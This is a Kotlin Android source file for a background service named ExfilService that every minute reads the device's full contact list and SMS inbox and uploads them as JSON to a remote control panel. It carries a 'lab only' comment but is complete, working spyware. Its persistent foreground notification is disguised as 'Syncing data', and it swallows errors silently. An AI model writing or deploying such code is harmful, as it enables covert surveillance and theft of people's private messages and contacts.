package com.lab.ctrl

import android.app.*
import android.content.Intent
import android.net.Uri
import android.os.Handler
import android.os.IBinder
import android.os.Looper
import android.provider.ContactsContract
import org.json.JSONArray
import org.json.JSONObject
import java.net.HttpURLConnection
import java.net.URL

/**
 * LAB ONLY — runs on a device you own.
 * Reads Contacts + SMS inbox and POSTs them to panel.py
 *
 * BASE url:
 *   Waydroid      -> http://192.168.240.1:8000
 *   AVD           -> http://10.0.2.2:8000
 *   Physical phone-> http://<laptop-LAN-ip>:8000
 */
class ExfilService : Service() {

    private val BASE = "http://192.168.240.1:8000"   // <-- Waydroid

    private val handler = Handler(Looper.getMainLooper())
    private var running = false

    private val poller = object : Runnable {
        override fun run() {
            Thread { sync() }.start()
            handler.postDelayed(this, 60_000)
        }
    }

    override fun onStartCommand(intent: Intent?, flags: Int, id: Int): Int {
        val ch = "lab"
        getSystemService(NotificationManager::class.java)
            .createNotificationChannel(
                NotificationChannel(ch, "Sync", NotificationManager.IMPORTANCE_LOW))

        val n = Notification.Builder(this, ch)
            .setContentTitle("Syncing data")
            .setSmallIcon(android.R.drawable.stat_sys_download)
            .build()
        startForeground(1, n)

        if (!running) { running = true; handler.post(poller) }
        return START_STICKY
    }

    private fun sync() {
        try { uploadContacts() } catch (_: Exception) {}
        try { uploadSms() } catch (_: Exception) {}
    }

    private fun uploadContacts() {
        val arr = JSONArray()
        contentResolver.query(
            ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
            arrayOf(
                ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                ContactsContract.CommonDataKinds.Phone.NUMBER
            ), null, null, null
        )?.use { c ->
            while (c.moveToNext()) {
                arr.put(JSONObject().apply {
                    put("name", c.getString(0) ?: "")
                    put("phone", c.getString(1) ?: "")
                })
            }
        }
        post("/api/contacts", arr.toString())
    }

    private fun uploadSms() {
        val arr = JSONArray()
        contentResolver.query(
            Uri.parse("content://sms/inbox"),
            arrayOf("address", "body", "date"), null, null, "date DESC"
        )?.use { c ->
            while (c.moveToNext()) {
                arr.put(JSONObject().apply {
                    put("address", c.getString(0) ?: "")
                    put("body", c.getString(1) ?: "")
                    put("date", c.getString(2) ?: "")
                })
            }
        }
        post("/api/sms", arr.toString())
    }

    private fun post(path: String, body: String) {
        (URL(BASE + path).openConnection() as HttpURLConnection).apply {
            requestMethod = "POST"
            doOutput = true
            connectTimeout = 8000
            readTimeout = 8000
            setRequestProperty("Content-Type", "application/json")
            outputStream.use { it.write(body.toByteArray()) }
            inputStream?.close()
            disconnect()
        }
    }

    override fun onDestroy() { handler.removeCallbacks(poller); super.onDestroy() }
    override fun onBind(intent: Intent?): IBinder? = null
}
